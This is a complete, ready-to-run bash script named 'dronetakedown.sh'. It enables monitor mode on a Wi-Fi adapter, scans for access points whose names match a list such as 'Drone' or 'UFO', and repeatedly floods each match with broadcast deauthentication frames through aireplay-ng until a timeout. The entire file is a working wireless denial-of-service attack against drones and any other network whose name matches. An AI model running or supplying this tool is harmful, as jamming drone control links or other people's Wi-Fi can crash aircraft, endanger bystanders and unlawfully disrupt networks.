#!/usr/bin/env bash
set -euo pipefail

# Simple automation to:
# 1) Enable monitor mode
# 2) Find the drone AP(s) by SSID substring
# 3) Deauth clients from the drone WiFi with a broadcast burst
#
# Usage:
#   sudo ./dronetakedown.sh [iface] [ssid1,ssid2,...] [timeout]
#
# All three arguments are optional:
#   iface    Monitor-capable Wi-Fi interface. If omitted, the first wireless
#            interface is auto-detected (one already in monitor mode is preferred).
#   ssids    Comma-separated SSID substrings. If omitted, falls back to
#            ssid_list.txt beside this script (one SSID per line), then to the
#            built-in default below.
#   timeout  Seconds to keep sending deauth bursts. Defaults to DEFAULT_TIMEOUT.
#
# Examples:
#   sudo ./dronetakedown.sh                          # auto everything
#   sudo ./dronetakedown.sh wlan0                     # explicit iface, default SSIDs/timeout
#   sudo ./dronetakedown.sh wlan0 Drone,AMETA 120     # fully explicit

DEFAULT_SSID_LIST="Drone,AMETA,UFO"
DEFAULT_TIMEOUT=40

IFACE="${1:-}"
SSID_LIST="${2:-}"
TIMEOUT="${3:-}"

# --- Resolve the SSID list: CLI arg > ssid_list.txt beside script > default ---
SSID_FILE="$(dirname "$0")/ssid_list.txt"
SSID_SOURCE="argument"
if [[ -z "$SSID_LIST" && -s "$SSID_FILE" ]]; then
  # One SSID phrase per line -> comma-separated; strip CRs and blank lines.
  SSID_LIST="$(tr -d '\r' < "$SSID_FILE" | sed '/^[[:space:]]*$/d' | paste -sd',' -)"
  SSID_SOURCE="ssid_list.txt"
fi
if [[ -z "$SSID_LIST" ]]; then
  SSID_LIST="$DEFAULT_SSID_LIST"
  SSID_SOURCE="default"
fi

# Normalise: collapse repeated/leading/trailing separators so no empty entry
# (which would become "||" and match every SSID) slips into the pattern.
SSID_LIST="$(printf '%s' "$SSID_LIST" | sed 's/,\{2,\}/,/g; s/^,//; s/,$//')"

# Create regex alternation pattern from the list, escaping special characters.
REGEX=$(printf '%s' "$SSID_LIST" |
    sed 's/[][(){}.^$*+?|\\/]/\\\\&/g; s/,/|/g')
SSID_PATTERN="($REGEX)"

# --- Resolve the timeout: CLI arg > default; must be a positive integer ---
if [[ -z "$TIMEOUT" ]]; then
  TIMEOUT="$DEFAULT_TIMEOUT"
fi
if ! [[ "$TIMEOUT" =~ ^[0-9]+$ ]] || [[ "$TIMEOUT" -le 0 ]]; then
  echo "[!] Invalid timeout '$TIMEOUT'; using ${DEFAULT_TIMEOUT}s" >&2
  TIMEOUT="$DEFAULT_TIMEOUT"
fi

if [[ "$EUID" -ne 0 ]]; then
  echo "[-] Please run as root (sudo)" >&2
  exit 1
fi

for cmd in airmon-ng airodump-ng aireplay-ng iw iwconfig; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "[-] Required command '$cmd' not found. Install aircrack-ng and wireless tools." >&2
    exit 1
  fi
done

# Auto-detect a wireless interface when none was supplied. A netdev is wireless
# iff it exposes /sys/class/net/<if>/phy80211.
if [[ -z "$IFACE" ]]; then
  WCANDS=()
  for _d in /sys/class/net/*/phy80211; do
    [[ -e "$_d" ]] || continue
    WCANDS+=("$(basename "$(dirname "$_d")")")
  done
  if (( ${#WCANDS[@]} > 0 )); then
    # Prefer an interface already in monitor mode (reuse a previous run).
    for _i in "${WCANDS[@]}"; do
      if iw dev "$_i" info 2>/dev/null | grep -q "type monitor"; then
        IFACE="$_i"; break
      fi
    done
    if [[ -z "$IFACE" ]]; then IFACE="${WCANDS[0]}"; fi
    echo "[*] No interface given; auto-detected wireless interface: $IFACE"
    if (( ${#WCANDS[@]} > 1 )); then
      echo "    (multiple found: ${WCANDS[*]} - using $IFACE; pass one to override)"
    fi
  fi
fi

if [[ -z "$IFACE" ]]; then
  echo "[-] No wireless interface supplied and none could be auto-detected." >&2
  echo "    Is a monitor-capable USB Wi-Fi adapter attached? Check: iw dev / lsusb" >&2
  exit 1
fi

echo "[*] Interface: $IFACE | SSID pattern: $SSID_PATTERN (from $SSID_SOURCE) | timeout: ${TIMEOUT}s"

# Accept either "${IFACE}mon" (e.g. wlan1mon) or the generic "wlan0mon" as the
# monitor-mode interface, since airmon-ng naming varies by driver/version.
MON_CANDIDATES=("${IFACE}mon" "wlan0mon")

# Print the first candidate interface that currently exists, else return 1.
find_mon_iface() {
  local cand existing
  existing="$(iw dev | awk '$1=="Interface"{print $2}')"
  for cand in "${MON_CANDIDATES[@]}"; do
    if grep -qx "$cand" <<<"$existing"; then
      printf '%s\n' "$cand"
      return 0
    fi
  done
  return 1
}

echo "[*] Enabling monitor mode on $IFACE (candidates: ${MON_CANDIDATES[*]})..."
# If a monitor iface already exists, don't restart it
if ! MON_IFACE="$(find_mon_iface)"; then
  airmon-ng check kill >/dev/null 2>&1 || true
  airmon-ng start "$IFACE"
fi

if ! MON_IFACE="$(find_mon_iface)"; then
  echo "[-] Failed to create monitor interface (tried: ${MON_CANDIDATES[*]})" >&2
  exit 1
fi

echo "[*] Using monitor interface: $MON_IFACE"

TMPDIR="$(mktemp -d)"
CAP_BASE="$TMPDIR/drone-scan"
CSV_FILE="${CAP_BASE}-01.csv"
# Keep all writes off the (read-only) share: parsed AP list lives in TMPDIR too.
TAKEDOWN_CSV="$TMPDIR/takedown.csv"

#----------------------------------------------------
# This is the function to scan for drone SSIDs
scan() {

echo "[*] Scanning for drone SSID containing SSIDs within '$SSID_LIST' (~6 seconds)..."
echo "    (You will see airodump-ng output at the end of this scan)"

# Run airodump, both 2.4 and 5 Ghz bands, and write to temp file
airodump-ng --band abg --write "$CAP_BASE" --output-format csv "$MON_IFACE" >/dev/null 2>&1 &
AIRO_PID=$!

# Let it run ~6 seconds
sleep 6

# Stop airodump-ng cleanly
kill -INT "$AIRO_PID" 2>/dev/null || true
wait "$AIRO_PID" 2>/dev/null || true

if [[ ! -f "$CSV_FILE" ]]; then
  echo "[-] No CSV file produced by airodump-ng. Nothing captured?" >&2
  exit 1
fi

cat "$CSV_FILE"

# Parse the AP section in the CVS file: lines before "Station MAC"
# CSV columns: BSSID, First time seen, Last time seen, channel, speed, privacy,...
# Pick all APs whose ESSID contains SSID_PATTERN (case-sensitive) and write into file takedown.txt
# This replaces the previous takedown.txt file
awk -F',' -v pat="$SSID_PATTERN" '
    /Station MAC/ {exit}        # stop when station section starts
    NR>2 {                      # skip header lines
      essid=$14
      gsub(/^ +| +$/,"",essid)
      if (essid ~ pat) {
        bssid=$1; ch=$4
        gsub(/^[ ]+|[ ]+$/,"",bssid)
        gsub(/^[ ]+|[ ]+$/,"",ch)
        print bssid "," ch "," essid
      }
    }
  ' "$CSV_FILE" > "$TAKEDOWN_CSV"

# To create interval of 10 seconds
#sleep 4
}

#-------------------------------------------------
# This is the function to take down a located drone
takedown() {

  while IFS=',' read -r LOCAL_BSSID LOCAL_CH LOCAL_ESSID; do
    echo "[*] Deauth burst for drone: ESSID = $LOCAL_ESSID, BSSID = $LOCAL_BSSID, CH = $LOCAL_CH"
    echo "[*] Locking $MON_IFACE to channel $LOCAL_CH..."
  if ! iwconfig "$MON_IFACE" channel "$LOCAL_CH" >/dev/null 2>&1; then
    echo "[-] Failed to set channel on $MON_IFACE" >&2
    exit 1
  fi
  
  #takedown
  echo "[*] Sending broadcast deauth to $LOCAL_BSSID"
  echo ""


  for ((i=1; i<=ROUNDS; i++)); do
    aireplay-ng --deauth "$DEAUTH_COUNT" -a "$LOCAL_BSSID" "$MON_IFACE" >/dev/null 2>&1
    sleep "$SLEEP_BETWEEN"
  done

done < "$TAKEDOWN_CSV"

}

#-----------------------------------------------
#MAIN

# Scan once for matching APs and record them in $TAKEDOWN_CSV.
scan </dev/null

if [[ ! -s "$TAKEDOWN_CSV" ]]; then
  echo "[*] No APs matched pattern $SSID_PATTERN; nothing to take down."
else
  # Takedown all APs who appear in the CSV file.
  echo "[*] starting takedown of located drones"
  ROUNDS=1        # how many bursts
  DEAUTH_COUNT=1  # deauth frames per burst
  SLEEP_BETWEEN=0 # seconds between bursts
  echo "[*] $ROUNDS bursts per drone, $DEAUTH_COUNT deauth frames per burst, $SLEEP_BETWEEN seconds in between drones"
  echo ""

  #takedown loop
  SECONDS=0
  end=$((SECONDS + TIMEOUT))
  while [ "$SECONDS" -lt "$end" ]; do
    takedown </dev/null
  done
fi

# Cleanup of environment
echo "[*] returning $MON_IFACE to normal managed mode"
airmon-ng stop "$MON_IFACE" && systemctl restart NetworkManager
